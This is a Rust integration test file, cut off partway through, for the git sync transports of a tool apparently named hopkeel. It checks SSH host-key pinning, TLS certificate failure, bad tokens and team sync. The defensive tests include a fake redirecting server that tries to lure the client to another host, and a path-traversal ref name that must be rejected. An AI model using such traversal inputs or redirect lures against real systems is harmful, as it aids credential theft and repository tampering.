//! Sync transports end to end (M3 Task 6): local bare remotes, the sshd and Gitea fixtures
//! (`scripts/it-up.sh`) and a local redirecting listener. Skipped unless `HOPKEEL_IT=1`.
// Marks the whole file as test code, so clippy.toml's allow-unwrap/expect-in-tests covers the helpers too.
#![cfg(test)]
use std::io::{Read, Write};
use std::net::TcpListener;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use hopkeel_core::model::{EntityId, KnownHostEntry};
use hopkeel_core::ssh::known_hosts::KnownHosts;
use hopkeel_core::ssh::{Connection, Hop, ResolvedAuth};
use hopkeel_core::store::{ChangeId, GitStore, VaultStore};
use hopkeel_core::sync::transport::{dial_strict, Credential, HttpsCtx, RemoteUrl, TransportCtx};
use hopkeel_core::sync::{GitRemote, PushOutcome, SyncProvider, INCOMING};
use hopkeel_core::CoreError;
use secrecy::{ExposeSecret, SecretString};
use ssh_key::PublicKey;

#[expect(
    clippy::print_stderr,
    reason = "tells the developer why the tests were skipped"
)]
fn enabled() -> bool {
    let on = std::env::var("HOPKEEL_IT").as_deref() == Ok("1");
    if !on {
        eprintln!("skipping: set HOPKEEL_IT=1 and run scripts/it-up.sh");
    }
    on
}

/// The ssh tests share the fixture's bare remotes; the pushing Gitea tests share priya/vault.
static SSH: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());
static GITEA_REPO: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

fn fixtures() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../tests/fixtures")
}

fn ca_pem() -> String {
    std::fs::read_to_string(fixtures().join("gitea/ca/ca.pem")).unwrap()
}

fn token(user: &str) -> SecretString {
    let t = std::fs::read_to_string(fixtures().join(format!("gitea/state/{user}.token"))).unwrap();
    SecretString::from(t.trim().to_string())
}

/// Runs a blocking provider call off the runtime, bounded.
async fn blocking<T: Send + 'static>(f: impl FnOnce() -> T + Send + 'static) -> T {
    tokio::time::timeout(Duration::from_secs(60), tokio::task::spawn_blocking(f))
        .await
        .expect("timed out after 60 s")
        .unwrap()
}

fn ctx(url: &str, ssh: Option<Arc<Connection>>, https: Option<HttpsCtx>) -> TransportCtx {
    TransportCtx {
        url: RemoteUrl::parse(url).unwrap(),
        ssh,
        https,
        rt: tokio::runtime::Handle::current(),
    }
}

fn https(url: &str, user: &str, tok: SecretString, ca: Option<String>) -> GitRemote {
    GitRemote::new(ctx(
        url,
        None,
        Some(HttpsCtx {
            ca_pem: ca,
            cred: Credential::Token {
                user: user.into(),
                token: tok,
            },
        }),
    ))
}

/// The git store a git remote's `clone_into` made.
fn git_store(s: Box<dyn VaultStore>) -> GitStore {
    let any: Box<dyn std::any::Any> = s;
    *any.downcast().unwrap()
}

fn write_commit(s: &mut GitStore, dir: &Path, name: &str, data: &[u8]) -> ChangeId {
    std::fs::write(dir.join(name), data).unwrap();
    s.commit(&[PathBuf::from(name)], &format!("write {name}"), None)
        .unwrap()
}

/// Incompressible bytes (xorshift), so a push really moves `n` bytes.
fn noise(n: usize) -> Vec<u8> {
    let mut x: u64 = 0x9e37_79b9_7f4a_7c15 ^ u64::from(std::process::id());
    (0..n)
        .map(|_| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            x as u8
        })
        .collect()
}

/// Clone, push (plain, refused, leased), fetch and the pairing refs against one remote, as two
/// members `a` and `b`. Works on a remote that already has history (re-runs).
fn exercise(a: &GitRemote, b: &GitRemote, big: Option<usize>) {
    let tmp = tempfile::tempdir().unwrap();
    let (da, db) = (tmp.path().join("a"), tmp.path().join("b"));

    let mut sa = git_store(a.clone_into(&da).unwrap());
    let tip0 = sa.get_ref(INCOMING).unwrap();
    assert_eq!(a.is_empty().unwrap(), tip0.is_none());
    let content = format!("hello {}", EntityId::new());
    let h1 = write_commit(&mut sa, &da, "f", content.as_bytes());
    match &tip0 {
        None => assert_eq!(a.push(&sa, &h1, None).unwrap(), PushOutcome::Pushed),
        Some(t0) => {
            // h1 does not build on the remote's history.
            assert_eq!(a.push(&sa, &h1, None).unwrap(), PushOutcome::RemoteAhead);
            assert_eq!(
                a.push(&sa, &h1, Some(&h1)).unwrap(),
                PushOutcome::RemoteAhead
            );
            assert_eq!(a.push(&sa, &h1, Some(t0)).unwrap(), PushOutcome::Pushed);
        }
    }
    assert!(!a.is_empty().unwrap());

    let mut sb = git_store(b.clone_into(&db).unwrap());
    assert_eq!(sb.get_ref(INCOMING).unwrap(), Some(h1.clone()));
    assert_eq!(
        sb.read_at(&h1, "f").unwrap().as_deref(),
        Some(content.as_bytes())
    );
    // Nothing is checked out by a clone.
    assert_eq!(sb.head().unwrap(), None);
    assert!(!db.join("f").exists());

    let data = big.map(noise).unwrap_or_else(|| b"second".to_vec());
    let h2 = write_commit(&mut sa, &da, "g", &data);
    let t = Instant::now();
    assert_eq!(a.push(&sa, &h2, None).unwrap(), PushOutcome::Pushed);
    let pushed = t.elapsed();
    let t = Instant::now();
    assert_eq!(b.fetch(&mut sb).unwrap(), Some(h2.clone()));
    let fetched = t.elapsed();
    // Read through git: a big payload is over the vault-file cap `read_at` enforces.
    let got = git2::Repository::open(&db).unwrap();
    let blob = got
        .find_commit(git2::Oid::from_str(&h2.0).unwrap())
        .unwrap()
        .tree()
        .unwrap()
        .get_name("g")
        .unwrap()
        .id();
    assert_eq!(got.find_blob(blob).unwrap().content(), &data[..]);
    if let Some(n) = big {
        // Logged to watch for the one-off 12 s fetch seen in the Step 0 spike.
        report(&format!("{n} B push {pushed:?}, fetch {fetched:?}"));
    }

    // Pairing refs (Task 15).
    let id = EntityId::new();
    let prefix = format!("refs/hopkeel/pairing/{id}/");
    a.push_ref(&sa, &format!("{prefix}request"), b"req")
        .unwrap();
    a.push_ref(&sa, &format!("{prefix}approved"), b"ok")
        .unwrap();
    a.push_ref(&sa, &format!("{prefix}approved"), b"ok2")
        .unwrap();
    let got = b.fetch_refs(&mut sb, &prefix).unwrap();
    assert_eq!(
        got,
        vec![
            (format!("{prefix}approved"), Some(b"ok2".to_vec())),
            (format!("{prefix}request"), Some(b"req".to_vec())),
        ]
    );
    b.delete_ref(&format!("{prefix}approved")).unwrap();
    assert_eq!(
        a.fetch_refs(&mut sa, &prefix).unwrap(),
        vec![(format!("{prefix}request"), Some(b"req".to_vec()))]
    );
    a.delete_ref(&format!("{prefix}request")).unwrap();
    assert!(b.fetch_refs(&mut sb, &prefix).unwrap().is_empty());
    // Only refs under refs/hopkeel/ are ever written or deleted this way.
    for bad in [
        "refs/heads/main",
        INCOMING,
        "refs/hopkeel/../heads/main",
        "refs/hopkeel/",
    ] {
        assert!(
            matches!(a.push_ref(&sa, bad, b"x"), Err(CoreError::InvalidInput(_))),
            "{bad}"
        );
        assert!(
            matches!(a.delete_ref(bad), Err(CoreError::InvalidInput(_))),
            "{bad}"
        );
    }
    assert!(matches!(
        b.fetch_refs(&mut sb, "refs/heads/"),
        Err(CoreError::InvalidInput(_))
    ));
    // main is untouched by all of it.
    assert_eq!(b.fetch(&mut sb).unwrap(), Some(h2));
}

/// Another member moves `main` between this push's check and its send: the push must come back
/// `RemoteAhead` and the other member's change must survive (the lease is a compare-and-swap).
fn lease_race(make: impl Fn() -> GitRemote) {
    let tmp = tempfile::tempdir().unwrap();
    let (da, db, dc) = (
        tmp.path().join("a"),
        tmp.path().join("b"),
        tmp.path().join("c"),
    );
    let mut sa = git_store(make().clone_into(&da).unwrap());
    let lease = sa.get_ref(INCOMING).unwrap();
    let ha = write_commit(&mut sa, &da, "mine", b"overwrite");
    let won = Arc::new(std::sync::Mutex::new(None));
    let (b, w) = (make(), won.clone());
    let a = make().before_push(move || {
        let mut sb = git_store(b.clone_into(&db).unwrap());
        let tb = sb.get_ref(INCOMING).unwrap();
        let hb = write_commit(
            &mut sb,
            &db,
            "theirs",
            EntityId::new().to_string().as_bytes(),
        );
        assert_eq!(b.push(&sb, &hb, tb.as_ref()).unwrap(), PushOutcome::Pushed);
        *w.lock().unwrap() = Some(hb);
    });
    assert_eq!(
        a.push(&sa, &ha, lease.as_ref()).unwrap(),
        PushOutcome::RemoteAhead
    );
    let theirs = won.lock().unwrap().clone();
    assert!(theirs.is_some());
    let sc = git_store(make().clone_into(&dc).unwrap());
    assert_eq!(sc.get_ref(INCOMING).unwrap(), theirs);
}

#[tokio::test(flavor = "multi_thread")]
async fn lease_is_compare_and_swap_over_local_path() {
    if !enabled() {
        return;
    }
    let tmp = tempfile::tempdir().unwrap();
    let bare = tmp.path().join("remote.git");
    git2::Repository::init_opts(
        &bare,
        git2::RepositoryInitOptions::new()
            .bare(true)
            .initial_head("main"),
    )
    .unwrap();
    let url = bare.to_str().unwrap().to_owned();
    let rt = tokio::runtime::Handle::current();
    blocking(move || {
        let make = || {
            GitRemote::new(TransportCtx {
                url: RemoteUrl::parse(&url).unwrap(),
                ssh: None,
                https: None,
                rt: rt.clone(),
            })
        };
        // Once on an empty remote (create races), once on existing history (update races).
        lease_race(make);
        lease_race(make);
        // No temporary refs are left on the remote.
        let refs: Vec<String> = git2::Repository::open_bare(&url)
            .unwrap()
            .references()
            .unwrap()
            .map(|r| r.unwrap().name().unwrap().to_owned())
            .collect();
        assert_eq!(refs, vec!["refs/heads/main".to_string()]);
    })
    .await;
}

#[tokio::test(flavor = "multi_thread")]
async fn lease_is_compare_and_swap_over_ssh() {
    if !enabled() {
        return;
    }
    let _l = SSH.lock().await;
    let c = ssh_conn().await;
    let rt = tokio::runtime::Handle::current();
    blocking(move || {
        lease_race(|| {
            GitRemote::new(TransportCtx {
                url: RemoteUrl::parse("ssh://git@127.0.0.1:2201/home/git/vault.git").unwrap(),
                ssh: Some(c.clone()),
                https: None,
                rt: rt.clone(),
            })
        })
    })
    .await;
}

#[tokio::test(flavor = "multi_thread")]
async fn lease_is_compare_and_swap_over_https() {
    if !enabled() {
        return;
    }
    let _l = GITEA_REPO.lock().await;
    let (tok, ca) = (token("priya"), ca_pem());
    blocking(move || {
        lease_race(|| {
            https(
                GITEA,
                "priya",
                SecretString::from(tok.expose_secret().to_string()),
                Some(ca.clone()),
            )
        })
    })
    .await;
}

#[expect(clippy::print_stderr, reason = "timings for the developer")]
fn report(s: &str) {
    eprintln!("{s}");
}

#[tokio::test(flavor = "multi_thread")]
async fn bare_remote_clone_push_fetch_over_local_path() {
    if !enabled() {
        return;
    }
    let tmp = tempfile::tempdir().unwrap();
    let bare = tmp.path().join("remote.git");
    git2::Repository::init_opts(
        &bare,
        git2::RepositoryInitOptions::new()
            .bare(true)
            .initial_head("main"),
    )
    .unwrap();
    let r = GitRemote::new(ctx(bare.to_str().unwrap(), None, None));
    assert!(r.is_empty().unwrap());
    blocking(move || {
        exercise(&r, &r, None);
        // A second round meets existing history.
        exercise(&r, &r, None);
    })
    .await;
}

fn git_hop() -> Hop {
    let key = std::fs::read_to_string(fixtures().join("sshd/keys/id_ed25519")).unwrap();
    Hop {
        label: "direct".into(),
        host: "127.0.0.1".into(),
        port: 2201,
        username: "git".into(),
        identity: None,
        auth: ResolvedAuth::Key {
            private_key: SecretString::from(key),
            passphrase: None,
        },
        totp: None,
        proxy: None,
        agent_forward: false,
    }
}

fn pinned(key: Option<&str>) -> KnownHosts {
    let entries = key
        .map(|k| {
            let k = PublicKey::from_openssh(&std::fs::read_to_string(k).unwrap()).unwrap();
            KnownHostEntry {
                id: EntityId::new(),
                slug: "127-0-0-1-2201".into(),
                host: "127.0.0.1".into(),
                port: 2201,
                key_type: k.algorithm().as_str().into(),
                public_key: k.to_openssh().unwrap(),
            }
        })
        .into_iter()
        .collect();
    KnownHosts::new(entries, Some(PathBuf::from("/nonexistent/known_hosts"))).unwrap()
}

async fn ssh_conn() -> Arc<Connection> {
    let key = fixtures().join("sshd/hostkeys/direct_ed25519.pub");
    Arc::new(
        dial_strict(git_hop(), &pinned(Some(key.to_str().unwrap())))
            .await
            .unwrap(),
    )
}

#[tokio::test(flavor = "multi_thread")]
async fn ssh_clone_push_fetch_via_sshd_fixture() {
    if !enabled() {
        return;
    }
    let _l = SSH.lock().await;
    let c = ssh_conn().await;
    let r = GitRemote::new(ctx(
        "ssh://git@127.0.0.1:2201/home/git/vault.git",
        Some(c),
        None,
    ));
    // 5 MB of noise crosses the russh block_on bridge both ways.
    let r = blocking(move || {
        exercise(&r, &r, Some(5 << 20));
        r
    })
    .await;
    // Also from a plain thread with no runtime context (the bridge's block_on still works).
    let empty =
        tokio::task::spawn_blocking(move || std::thread::spawn(move || r.is_empty()).join())
            .await
            .unwrap()
            .expect("no panic off the runtime");
    assert!(!empty.unwrap());
}

#[tokio::test(flavor = "multi_thread")]
async fn ssh_connection_to_another_port_than_the_url_is_refused() {
    if !enabled() {
        return;
    }
    let _l = SSH.lock().await;
    let c = ssh_conn().await;
    let r = GitRemote::new(ctx(
        "ssh://git@127.0.0.1:2202/home/git/vault.git",
        Some(c),
        None,
    ));
    let e = blocking(move || r.is_empty()).await.unwrap_err();
    assert!(matches!(e, CoreError::InvalidInput(_)), "{e:?}");
}

#[tokio::test(flavor = "multi_thread")]
async fn two_concurrent_ssh_fetches_use_their_own_context() {
    if !enabled() {
        return;
    }
    let _l = SSH.lock().await;
    let c = ssh_conn().await;
    let remote = |repo: &str| {
        GitRemote::new(ctx(
            &format!("ssh://git@127.0.0.1:2201/home/git/{repo}.git"),
            Some(c.clone()),
            None,
        ))
    };
    let (rv, ro) = (Arc::new(remote("vault")), Arc::new(remote("other")));
    // A distinct tip in each remote.
    let (rv2, ro2) = (rv.clone(), ro.clone());
    let tips = blocking(move || {
        [rv2, ro2].map(|r| {
            let tmp = tempfile::tempdir().unwrap();
            // `(*r)`: on the Arc itself `clone_into` would be `ToOwned::clone_into`.
            let mut s = git_store((*r).clone_into(tmp.path()).unwrap());
            let h = write_commit(
                &mut s,
                tmp.path(),
                "who",
                EntityId::new().to_string().as_bytes(),
            );
            let lease = s.get_ref(INCOMING).unwrap();
            assert_eq!(r.push(&s, &h, lease.as_ref()).unwrap(), PushOutcome::Pushed);
            h
        })
    })
    .await;
    let barrier = Arc::new(std::sync::Barrier::new(2));
    let fetch = |r: Arc<GitRemote>| {
        let barrier = barrier.clone();
        tokio::task::spawn_blocking(move || {
            let tmp = tempfile::tempdir().unwrap();
            let mut s = GitStore::init(tmp.path()).unwrap();
            barrier.wait();
            r.fetch(&mut s).unwrap()
        })
    };
    let (a, b) = (fetch(rv), fetch(ro));
    assert_eq!(a.await.unwrap(), Some(tips[0].clone()));
    assert_eq!(b.await.unwrap(), Some(tips[1].clone()));
}

#[tokio::test(flavor = "multi_thread")]
async fn unknown_ssh_host_key_is_refused_without_prompt_in_core() {
    if !enabled() {
        return;
    }
    let r = dial_strict(git_hop(), &pinned(None)).await;
    assert!(
        matches!(r, Err(CoreError::HostKeyRejected)),
        "{:?}",
        r.err()
    );
    // A different pinned key is a hard mismatch.
    let other = fixtures().join("sshd/hostkeys/target_ed25519.pub");
    let r = dial_strict(git_hop(), &pinned(Some(other.to_str().unwrap()))).await;
    assert!(
        matches!(r, Err(CoreError::HostKeyMismatch(_))),
        "{:?}",
        r.err()
    );
    // Core never dials an ssh remote itself: without the app's connection there is no sync.
    let r = GitRemote::new(ctx(
        "ssh://git@127.0.0.1:2201/home/git/vault.git",
        None,
        None,
    ));
    let e = blocking(move || r.is_empty()).await;
    assert!(e.is_err());
}

const GITEA: &str = "https://localhost:3443/priya/vault.git";

#[tokio::test(flavor = "multi_thread")]
async fn https_clone_push_fetch_via_gitea_with_fixture_ca() {
    if !enabled() {
        return;
    }
    let _l = GITEA_REPO.lock().await;
    let priya = https(GITEA, "priya", token("priya"), Some(ca_pem()));
    let marco = https(GITEA, "marco", token("marco"), Some(ca_pem()));
    blocking(move || exercise(&priya, &marco, Some(1 << 20))).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn untrusted_certificate_fails_closed() {
    if !enabled() {
        return;
    }
    // Without the fixture CA only the OS store is trusted, which does not know it.
    let r = https(GITEA, "priya", token("priya"), None);
    let e = blocking(move || r.is_empty()).await.unwrap_err();
    assert!(
        matches!(&e, CoreError::Remote(m) if m.contains("certificate")),
        "{e}"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn wrong_token_is_401_with_nothing_saved() {
    if !enabled() {
        return;
    }
    let tmp = tempfile::tempdir().unwrap();
    let dir = tmp.path().join("clone");
    let r = https(
        GITEA,
        "priya",
        SecretString::from("wrong".to_string()),
        Some(ca_pem()),
    );
    let d = dir.clone();
    let (e, r) = blocking(move || (r.clone_into(&d).err(), r)).await;
    assert!(
        matches!(&e, Some(CoreError::AuthFailed { reason, .. }) if reason.contains("401")),
        "{e:?}"
    );
    assert!(!dir.exists(), "a failed clone leaves nothing behind");
    // A failed fetch into an existing store writes no incoming ref.
    let mut s = GitStore::init(&tmp.path().join("s")).unwrap();
    let (e, s) = blocking(move || (r.fetch(&mut s).err(), s)).await;
    assert!(matches!(e, Some(CoreError::AuthFailed { .. })), "{e:?}");
    assert_eq!(s.get_ref(INCOMING).unwrap(), None);
}

/// A TLS listener (fixture certificate, `localhost`) that answers every request with a redirect
/// to `location`, recording what it was sent.
fn redirector(
    location: impl Fn(u16) -> String + Send + 'static,
) -> (u16, std::sync::mpsc::Receiver<String>) {
    use rustls::pki_types::pem::PemObject;
    use rustls::pki_types::{CertificateDer, PrivateKeyDer};
    let ca = fixtures().join("gitea/ca");
    let certs: Vec<_> = CertificateDer::pem_file_iter(ca.join("server.pem"))
        .unwrap()
        .map(Result::unwrap)
        .collect();
    let key = PrivateKeyDer::from_pem_file(ca.join("server.key")).unwrap();
    let cfg = Arc::new(
        rustls::ServerConfig::builder_with_provider(Arc::new(
            rustls::crypto::ring::default_provider(),
        ))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(certs, key)
        .unwrap(),
    );
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        for tcp in l.incoming() {
            let Ok(tcp) = tcp else { return };
            let conn = rustls::ServerConnection::new(cfg.clone()).unwrap();
            let mut s = rustls::StreamOwned::new(conn, tcp);
            let mut req = vec![];
            let mut b = [0u8; 1];
            while !req.ends_with(b"\r\n\r\n") {
                match s.read(&mut b) {
                    Ok(1) => req.push(b[0]),
                    _ => break,
                }
            }
            let _ = tx.send(String::from_utf8_lossy(&req).into_owned());
            let _ = write!(
                s,
                "HTTP/1.1 302 Found\r\nLocation: {}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                location(port)
            );
            let _ = s.flush();
        }
    });
    (port, rx)
}

#[tokio::test(flavor = "multi_thread")]
async fn https_cross_host_redirect_is_refused() {
    if !enabled() {
        return;
    }
    // Needs no fixture container, only the checked-in CA.
    let elsewhere = TcpListener::bind("127.0.0.1:0").unwrap();
    let eport = elsewhere.local_addr().unwrap().port();
    elsewhere.set_nonblocking(true).unwrap();

    // Same host first (followed), then another host (refused): 127.0.0.1 is not localhost.
    let (port, rx) = redirector(move |port| {
        static N: AtomicUsize = AtomicUsize::new(0);
        if N.fetch_add(1, Ordering::SeqCst) == 0 {
            format!("https://localhost:{port}/moved/v.git/info/refs?service=git-upload-pack")
        } else {
            format!("https://127.0.0.1:{eport}/v.git/info/refs?service=git-upload-pack")
        }
    });
    let r = https(
        &format!("https://localhost:{port}/v.git"),
        "priya",
        SecretString::from("tok-must-not-leak".to_string()),
        Some(ca_pem()),
    );
    let e = blocking(move || r.is_empty()).await.unwrap_err();
    assert!(
        matches!(&e, CoreError::Remote(m) if m.contains("redirect") && m.contains("127.0.0.1")),
        "{e}"
    );
    assert!(!e.to_string().contains("tok-must-not-leak"));
    let reqs: Vec<String> = rx.try_iter().collect();
    assert_eq!(reqs.len(), 2, "{reqs:?}");
    assert!(reqs[0].starts_with("GET /v.git/info/refs?service=git-upload-pack "));
    assert!(reqs[1].starts_with("GET /moved/v.git/info/refs?service=git-upload-pack "));
    // The other host was never contacted.
    assert!(elsewhere.accept().is_err());
}

// ---------------------------------------------------------------------------------------------
// Task 7: the sync engine with two members, Priya (admin, creator) and Marco (editor on prod/).
// Every scenario runs on a fresh local bare remote (always) and on the Gitea fixture over TLS
// (with HOPKEEL_IT=1), where the remote is first reset to the new vault with a leased push.

mod team {
    use super::*;
    use hopkeel_core::change::summary::{describe, summarise};
    use hopkeel_core::change::{embed, FileHash, Kind, Manifest, Signed, Signer};
    use hopkeel_core::crypto::KeyStore;
    use hopkeel_core::merge::Choice;
    use hopkeel_core::model::{FolderPath, Host};
    use hopkeel_core::policy::{Device, Grant, Level, Member, Role};
    use hopkeel_core::sync::conflict::{conflict_detail, Took};
    use hopkeel_core::sync::outbox::{self, ADMIN_ONLY_SECRETS};
    use hopkeel_core::sync::review::{self, Endorsed, FileChange};
    use hopkeel_core::sync::{
        checkout_trusted, clone_remote, creator_trust, discard_local, pending_conflicts,
        push_my_version, resolve, resolve_checked, sync, Refusal, Resolved, SyncOutcome, SyncState,
    };
    use hopkeel_core::vault::Vault;
    use hopkeel_core::verify::{accept, security_relevant, Reason, TeamView, TrustState};
    use sha2::{Digest, Sha256};
    use std::collections::BTreeMap;
    use tempfile::TempDir;

    #[derive(Clone)]
    pub enum Where {
        Bare(PathBuf),
        Gitea,
    }

    pub fn remote(w: &Where, user: &str, rt: &tokio::runtime::Handle) -> GitRemote {
        match w {
            Where::Bare(p) => GitRemote::new(TransportCtx {
                url: RemoteUrl::parse(p.to_str().unwrap()).unwrap(),
                ssh: None,
                https: None,
                rt: rt.clone(),
            }),
            Where::Gitea => GitRemote::new(TransportCtx {
                url: RemoteUrl::parse(GITEA).unwrap(),
                ssh: None,
                https: Some(HttpsCtx {
                    ca_pem: Some(ca_pem()),
                    cred: Credential::Token {
                        user: user.into(),
                        token: token(user),
                    },
                }),
                rt: rt.clone(),
            }),
        }
    }

    pub fn bare(tmp: &TempDir) -> Where {
        let p = tmp.path().join("remote.git");
        git2::Repository::init_opts(
            &p,
            git2::RepositoryInitOptions::new()
                .bare(true)
                .initial_head("main"),
        )
        .unwrap();
        Where::Bare(p)
    }

    pub struct Dev {
        _kd: TempDir,
        pub ks: Arc<KeyStore>,
    }

    pub fn dev(name: &str) -> Dev {
        let kd = TempDir::new().unwrap();
        let (ks, _rk) =
            KeyStore::create_with_work_factor(kd.path(), &SecretString::from("p"), name, 1)
                .unwrap();
        Dev {
            _kd: kd,
            ks: Arc::new(ks),
        }
    }

    pub struct Peer {
        pub dev: Dev,
        _dir: TempDir,
        pub root: PathBuf,
        pub conflicts: PathBuf,
        pub vault: Vault,
        pub trust: TrustState,
        pub remote: GitRemote,
    }

    impl Peer {
        pub fn sync(&mut self) -> SyncOutcome {
            sync(
                &mut self.vault,
                &self.remote,
                &mut self.trust,
                &*self.dev.ks,
                &self.conflicts,
            )
            .unwrap()
        }
        /// Send everything waiting (owner R2, Ready to send › Send all), then a round.
        pub fn send(&mut self) -> SyncOutcome {
            let last =
                outbox::waiting(&self.vault, &*self.dev.ks, self.trust.trusted_head.as_ref())
                    .unwrap()
                    .last()
                    .cloned();
            if let Some(last) = last {
                outbox::release(
                    &mut self.vault,
                    &*self.dev.ks,
                    self.trust.trusted_head.as_ref(),
                    &last,
                )
                .unwrap();
            }
            self.sync()
        }
        pub fn store_range_len(&self, from: &ChangeId) -> usize {
            let st = self.vault.store().unwrap();
            st.range(Some(from), &self.head()).unwrap().len()
        }
        pub fn head(&self) -> ChangeId {
            self.vault.store().unwrap().head().unwrap().unwrap()
        }
        pub fn host(&self, label: &str) -> Host {
            self.vault
                .hosts()
                .map(|(_, h)| h)
                .find(|h| h.label == label)
                .cloned()
                .unwrap_or_else(|| panic!("no host {label}"))
        }
        pub fn has_host(&self, label: &str) -> bool {
            self.vault.hosts().any(|(_, h)| h.label == label)
        }
        pub fn edit(&mut self, label: &str, f: impl FnOnce(&mut Host)) {
            let mut h = self.host(label);
            f(&mut h);
            self.vault.put_host(&prod(), h).unwrap();
        }
        /// The remote's main, read through a scratch clone.
        pub fn remote_tip(&self) -> Option<ChangeId> {
            let d = TempDir::new().unwrap();
            self.remote
                .clone_into(&d.path().join("c"))
                .unwrap()
                .get_ref(INCOMING)
                .unwrap()
        }
    }

    pub fn prod() -> FolderPath {
        FolderPath::new(vec!["prod".into()]).unwrap()
    }

    pub fn host(label: &str) -> Host {
        Host {
            detect_os: None,
            agent_forward: None,
            totp: None,
            id: EntityId::new(),
            slug: String::new(),
            label: label.into(),
            hostname: format!("{}.example.com", label.to_lowercase()),
            port: None,
            username: None,
            identity: None,
            no_identity: false,
            proxy: None,
            no_proxy: false,
            no_startup_snippet: false,
            jump: None,
            env: BTreeMap::new(),
            startup_snippet: None,
            tags: vec![],
            terminal: None,
        }
    }

    /// Priya creates the team vault with hosts Db and Web in prod/ and publishes it.
    pub fn create(w: &Where, rt: &tokio::runtime::Handle) -> Peer {
        let d = dev("priya-laptop");
        let dir = TempDir::new().unwrap();
        let root = dir.path().join("vault");
        let mut vault =
            Vault::create_team(&root, "team", d.ks.clone(), &d.ks.recovery_recipient()).unwrap();
        vault.put_host(&prod(), host("Db")).unwrap();
        vault.put_host(&prod(), host("Web")).unwrap();
        let trust = creator_trust(vault.id(), &*d.ks);
        let r = remote(w, "priya", rt);
        let mut p = Peer {
            dev: d,
            conflicts: dir.path().join("conflicts"),
            _dir: dir,
            root,
            vault,
            trust,
            remote: r,
        };
        if p.remote.is_empty().unwrap() {
            // The creator's first push to an empty remote.
            let o = p.sync();
            assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
            assert!(o.pushed > 0);
        } else {
            // Gitea keeps history across tests: reset it to this vault (an admin's leased push).
            let mut s = GitStore::open(&p.root).unwrap();
            let old = p.remote.fetch(&mut s).unwrap().unwrap();
            let head = s.head().unwrap().unwrap();
            assert_eq!(
                p.remote.push(&s, &head, Some(&old)).unwrap(),
                PushOutcome::Pushed
            );
        }
        // The trusted head now comes from the remote.
        let o = p.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert_eq!(p.trust.trusted_head, Some(p.head()));
        p
    }

    pub fn member_of(ks: &KeyStore, by: &KeyStore) -> Member {
        Member {
            id: ks.person(),
            slug: ks.person().to_string(),
            name: ks.device_name().to_owned(),
            role: Role::Member,
            recovery: ks.recovery_recipient().to_string(),
            devices: vec![Device {
                id: ks.device(),
                name: ks.device_name().to_owned(),
                age: ks.age_recipient().to_string(),
                ssh: ks.public_key().to_openssh().unwrap(),
                added: 1,
                added_by: Some(by.device()),
            }],
        }
    }

    /// Priya adds `d` as an editor on prod/ and pushes.
    pub fn add_member(priya: &mut Peer, d: &Dev) {
        priya
            .vault
            .put_members(&member_of(&d.ks, &priya.dev.ks))
            .unwrap();
        priya
            .vault
            .put_access(&[Grant {
                person: d.ks.person(),
                area: "prod/".into(),
                level: Level::Editor,
            }])
            .unwrap();
        let o = priya.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 2),
            "{o:?}"
        );
    }

    /// Clone as `d`, trusting on first use every admin the clone shows, and open the vault.
    pub fn join(
        w: &Where,
        user: &str,
        d: Dev,
        rt: &tokio::runtime::Handle,
    ) -> (Peer, Option<CoreError>) {
        let dir = TempDir::new().unwrap();
        let root = dir.path().join("vault");
        let r = remote(w, user, rt);
        let mut c = clone_remote(&r, &root, Some(&d.ks.public_key())).unwrap();
        let mut trust = TrustState::new(c.vault);
        trust.admins = c.first_use.admins.iter().map(|a| a.2.clone()).collect();
        let o = checkout_trusted(&mut *c.store, &mut trust).unwrap();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert_eq!(trust.trusted_head.as_ref(), Some(&c.tip));
        drop(c);
        let (vault, err) =
            Vault::open_clone(&root, Some(d.ks.clone()), trust.trusted_head.as_ref()).unwrap();
        (
            Peer {
                dev: d,
                conflicts: dir.path().join("conflicts"),
                _dir: dir,
                root,
                vault,
                trust,
                remote: r,
            },
            err,
        )
    }

    /// Priya and Marco, both up to date.
    pub fn team(w: &Where, rt: &tokio::runtime::Handle) -> (Peer, Peer) {
        let mut priya = create(w, rt);
        let m = dev("marco-laptop");
        add_member(&mut priya, &m);
        let (marco, err) = join(w, "marco", m, rt);
        assert!(err.is_none(), "{err:?}");
        assert!(!marco.vault.read_only());
        (priya, marco)
    }

    /// An outside change (a forge web edit: no manifest) on top of the remote's main.
    pub fn outside_edit(w: &Where, rt: &tokio::runtime::Handle) -> ChangeId {
        outside(w, rt, "hosts/prod/web.toml", |t| {
            String::from_utf8(t.unwrap())
                .unwrap()
                .replace("web.example.com", "forge.example.com")
                .into_bytes()
        })
    }

    /// An unsigned commit on top of the remote's main writing `rel` as `f(old bytes)`.
    pub fn outside(
        w: &Where,
        rt: &tokio::runtime::Handle,
        rel: &str,
        f: impl FnOnce(Option<Vec<u8>>) -> Vec<u8>,
    ) -> ChangeId {
        let d = TempDir::new().unwrap();
        let root = d.path().join("c");
        let r = remote(w, "priya", rt);
        let mut s = git_store(r.clone_into(&root).unwrap());
        let tip = s.get_ref(INCOMING).unwrap().unwrap();
        s.fast_forward(&tip).unwrap();
        let old = std::fs::read(root.join(rel)).ok();
        std::fs::write(root.join(rel), f(old)).unwrap();
        let u = s.commit(&[PathBuf::from(rel)], "web edit", None).unwrap();
        assert_eq!(r.push(&s, &u, None).unwrap(), PushOutcome::Pushed);
        u
    }

    /// `p` endorses `u` for the team through the review API (Task 16).
    pub fn endorse(p: &mut Peer, u: &ChangeId) -> ChangeId {
        match review::endorse(&mut p.vault, &mut p.trust, u, &*p.dev.ks, &p.conflicts).unwrap() {
            Endorsed::Made { id, .. } => id,
